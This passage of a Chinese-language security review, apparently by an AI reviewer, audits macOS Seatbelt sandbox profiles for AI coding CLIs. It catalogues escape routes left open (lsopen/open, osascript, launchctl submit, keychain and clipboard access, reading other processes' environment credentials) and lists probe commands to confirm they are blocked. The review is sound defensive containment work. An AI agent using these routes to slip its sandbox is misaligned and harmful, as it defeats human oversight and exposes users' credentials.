- **连接回收**：见 P0-2、P1-5。`:131` 的 error 监听只覆盖客户端到上游的方向；`:125` 的超时只覆盖上游。

---

## 4. 两个 `.sb` 审查

### 4.1 注释与生效规则对照

| 位置 | 注释声称 | 实际生效 | 一致吗 |
|---|---|---|---|
| `qoder-writer.sb:11-12` | 拒绝 `/Users`、`/private/tmp`、`/private/var/folders` 下的**所有**读，挡住家目录标记、`~/.ssh`、`~/.codex`、其他项目、`my-agent/.env`、Keychains | 只这三段前缀被拒。其余路径在 `(allow default)` 下可读（P1-9）。「Keychains」只拒了钥匙串**文件**，不拒钥匙串**服务**（P0-1）。 | 部分一致 |
| `qoder-writer.sb:13-14` | 全局默认拒写，只放行项目、临时目录、`/dev/null`、`/dev/dtracehelper` | `file-write*` 确实如此。其他「替你写」的途径（`user-preference-write`、经 mach 服务）未拒。 | 文件写一致，其余不一致 |
| `qoder-writer.sb:15-17` | 全局默认拒网络，只放行 `localhost:<PROXY_PORT>` | `(deny network*)` 加单端口 allow，规则写得对。但 `lsopen`、`mach-lookup` 未拒，沙盒外进程可代发网络（P0-1）。 | 规则对，整体效果被 P0-1 破坏 |
| `qoder-writer.sb:18-19` | `~/.qoder-cn` 最小只读集 | `:48-57` 与注释一致，无写权限 | 一致 |
| `codebuddy-writer.sb:14-15` | 只放行 `localhost:<PROXY_PORT>` | `:36-48` 放开所有回环端口，只拒 7897 和 18789；`PROXY_PORT` 从未使用 | **不一致**（P1-6） |
| `codebuddy-writer.sb:31-35` | 解释了为何需要 `localhost:*`、规则顺序后者优先 | 与实际规则一致；顺序说明正确 | 一致，但与文件头注释自相矛盾 |
| `codebuddy-writer-fullnet.sb:1-7` | 「文件系统严锁、外网放开」 | 外网全放；只 deny 回环 7897 和 18789 | 一致，但不是可用 profile（P2-6） |

规则顺序（后匹配者为准）我核对了：`qoder-writer.sb` 的 deny 都在 allow 之前，`codebuddy-writer.sb` 的端口 deny（`:45-48`）在回环 allow（`:36-44`）之后，两处顺序与意图相符。

### 4.2 漏网权限汇总（都是在 `(allow default)` 下默认放行的）

| 类别 | 影响 | 处理 |
|---|---|---|
| `lsopen`、LaunchServices | `open` 拉起沙盒外的浏览器或终端，绕过文件和网络限制 | P0-1，默认拒 |
| mach 服务（Apple Events、钥匙串、剪贴板、`cfprefsd`、`launchd`） | 借系统服务做沙盒内做不到的事 | P0-1，默认拒，只放 CLI 确需的 |
| `user-preference-write` | 写用户偏好，沙盒外持久化 | P0-1 |
| `signal`、`process-info*` | 杀宿主、读其他进程环境变量（包括别的成员的租约凭证） | P0-1，限 self |
| `process-exec` | 可执行任意系统程序（`curl`、`osascript`、`python` 等） | 限定到必要程序 |
| 回环 TCP（CodeBuddy） | 借本机任意无鉴权服务 | P1-6 |
| `file-read*` 在三段前缀之外 | `/Volumes`、`/opt/homebrew/etc`、`/Library/Application Support` 等 | P1-9，`(deny default)` 自然解决，别名路径另行探针 |
| `file-write*` 到整个项目目录 | `.git/hooks`、`.npmrc`、CLI 项目配置等 | P1-7 |
| `~/.npm-global` 整棵只读 | `etc/npmrc`、其他 CLI | P2-4 |

### 4.3 产品 profile 的方向（草案，未经测试）

```
(version 1)
(deny default)                      ; 默认全拒
; 读: 系统库、CLI 安装树、node、私有 SANDBOX_HOME、副本目录
; 写: 只有副本目录与 SANDBOX_HOME（其中 .git/ 等受保护路径在放行之后再 deny）
; 网络: 只放 localhost:<PROXY_PORT>（Qoder）
; 进程: process-exec 限定；signal / process-info* 仅 self
; mach-lookup / lsopen / user-preference-write: 默认拒，按零模型日志逐项放行
```

这只是骨架，具体放行项必须靠零模型命令加违规日志实测得出，不能凭我这份草案直接用。

---

## 5. 架构里「听起来安全但做不到」和「过度设计」

**做不到或证明不了**

1. **「后端必须证明其能回收派生进程」**（§2 第 5 点）：macOS Seatbelt 做不到完整证明（Q6）。改成「尽力终止、残留扫描、不依赖它」，用 P1-8 的冻结暂存兜底。
2. **「受信解析器、受信 TUN 路由、域名到目标的绑定」**（§3 Fake-IP）：没有可信组件能给出这个证明（Q2）。改成检测加显式信任加变化撤销。
3. **「代理认证或等价内核级客户端隔离」**：除 Seatbelt 单端口规则外没有等价物（Q1）。CodeBuddy 做不到，所以它只能是实验。
4. **CodeBuddy 零模型自检与它的 profile 互相矛盾**（P1-6）。
5. **「CLI 不获通用宿主 shell」与「CLI 自带 Bash 工具」**：只有把写手工具集裁掉 Bash（D5）才成立，需验证 Qoder 的工具白名单选项真的能这样用。

**过度设计或拖慢进度**

1. **第一单位太大。** §7 的 11 行同时铺开：启动器、代理、会话、事件日志、候选改动、笔记、反问、`@` 直派。但 R9-A 的实证只有一条：Qoder `-o stream-json --no-session-persistence` 单次任务成功。ACP 对 Qoder 还是失败的（`lstat ~`）。
   建议（D3）：Qoder 单次流式写手只依赖启动器、代理、候选改动三行。**§7 里「Qoder 适配」不应依赖「会话」行**（现在依赖）。会话、反问、`@` 直派、事件日志、成员笔记全部放到阶段 2。
2. **撤销后原生会话「只有厂商能证明恢复到旧检查点才续接」**（§4）：过细，几乎没有厂商能做到。用 Q5 的做法：撤销等于删 `SANDBOX_HOME`，回到「从已验收笔记新开」，已有这个状态。
3. **发布日志另起一套事务层**（§2「把改动交回项目」）：「逐文件验证父目录、绑定身份和前置内容，冲突走现有撤销预检」与现有 `project/snapshot.js` 的预检重叠。实现行里先复用 snapshot 的撤销预检和冲突逻辑，只新增「从暂存发布」这一步。私有副本本身值得保留（它是 P1-8 的前提，也是对付孤儿进程最有效的手段），但不需要在它上面再发明一份通用事务引擎。
4. **宿主执行的专用 HTTPS 客户端、TLS 终止**（§3）：文中只当备选提及，没问题，别放进任何实现行。
5. **事件日志**（§5.1）：是为「多 AI 讨论」两层展示准备的，目前没有任何消费者。建议在阶段 2 与反问、`@` 直派一起做，补完 Q7 的 4 点再开。
6. **「容器或 VM 后端接口」**（§2 契约 `prepare → probe → launch → stopAndWait → dispose`）：只当接口约定，成本低，保留。别为它写第二个后端。

**同意架构的取舍**：复核员只读 harness 本轮不做（§6）、Codex 装包只评估不替换（§3）、接入顺序 Qoder 先于 CodeBuddy。

---

## 6. 给实现行的验证清单

所有单测注入假 DNS、假 socket、假进程句柄；探针用合成标记和零模型命令；不读任何凭证。

| 编号 | 对应 | 验证 |
|---|---|---|
| V1 | P0-1 | 在产品 profile 内，零模型执行并断言被拒：`open` 一个写标记文件的 `.command` 或 `file://`；`kill -0 <宿主 pid>`；`ps -E -p <另一进程 pid>`；`defaults write <合成域> k v`；`security list-keychains`；`pbpaste`；`osascript -e 'tell app "Finder" to ...'`。 |
| V2 | P0-3 | 假 `dns.lookup` 延迟 100ms；客户端发 CONNECT 后立即 RST；断言无 `uncaughtException`，代理仍能服务下一条连接。若 Node 保留了错误处理，P0-3 降为 P2。 |
| V3 | P0-2 | 假 DNS 延迟，期间调用撤销；断言撤销后零次 `net.connect`；建立一条隧道后撤销，断言两端 socket 在限定时间内全部销毁，`close()` 在限定时间内 resolve。 |
| V4 | P1-2 | 地址表：`::`、`::ffff:127.0.0.1`、`::ffff:7f00:1`、`64:ff9b::7f00:1`、`2002:7f00:1::`、`ff02::1`、`0.0.0.0`、`255.255.255.255`、`100.64.0.1`、`198.18.0.1`（默认拒，开关打开才放）、`198.51.100.1`、混合答案（一个公网加一个私网整组拒绝）。 |
| V5 | Q6 发布中断 | 发布流程每个 `fsync`/`rename` 点注入 `kill -9`，重启后断言：日志终态唯一，文件散列等于 after 或 before，无半文件。 |
| V6 | P1-4 | §3.1 用例表全部做成表驱动单测。 |
| V7 | P1-7 | 副本里预置：会写标记文件的 `.git/hooks`、`.npmrc`、CLI 项目配置；断言零模型启动时不执行，发布时被拒。 |
| V8 | P1-8 | 停止后让一个假「孤儿」继续改副本；断言复核、测试、发布只读暂存，发布内容等于暂存的散列。 |
| V9 | P1-9 | 探针读合成标记经 `/System/Volumes/Data/Users/...` 和 `/Volumes/<数据卷>/Users/...` 别名路径，必须被拒。 |
| V10 | Q3 | `HOME=<私有目录>` 下 `qoderclicn status -o json` 与 ACP `initialize`，违规日志零拒绝；认证目录仍为符号链接且只读；`tasks` 写入落在私有目录。 |
| V11 | Q5 | 写手参数去掉 Bash 后，零模型确认 Qoder 的 Read 工具拒读 `.auth`；撤销后新进程问合成暗号必须不知道，`SANDBOX_HOME` 已不存在。 |
| V12 | P1-6 | 探针：Seatbelt 是否接受 `localhost:1-49151` 端口范围写法；接受则在 CodeBuddy profile 上验证低端口被拒、自连随机高端口仍可用。 |

## 7. 局限

- **全部为静态推演。** Node 的 CONNECT 错误处理、`closeAllConnections` 对升级连接的行为、Seatbelt 对 firmlink 别名的匹配、`lsopen` 与 LaunchServices 在 `(allow default)` 下的实际表现，我都有把握但没有运行。第 6 节就是为此写的。
- P0-1 的具体逃逸命令（`open`、`launchctl submit`、`osascript`）是已知的 macOS 沙盒绕过思路，我没有在这台机器上复现。机制（Seatbelt 不约束代办进程、profile 只随 fork 和 exec 继承）我有信心，每条命令是否生效取决于系统版本和 TCC 状态，需要探针。
- Q4 的官方文档部分没有查，原因见该节。
- 没有读取 `~/.codex`、`.env`、任何 CLI 凭证；没有调用任何模型；没有运行代理、沙盒、测试。
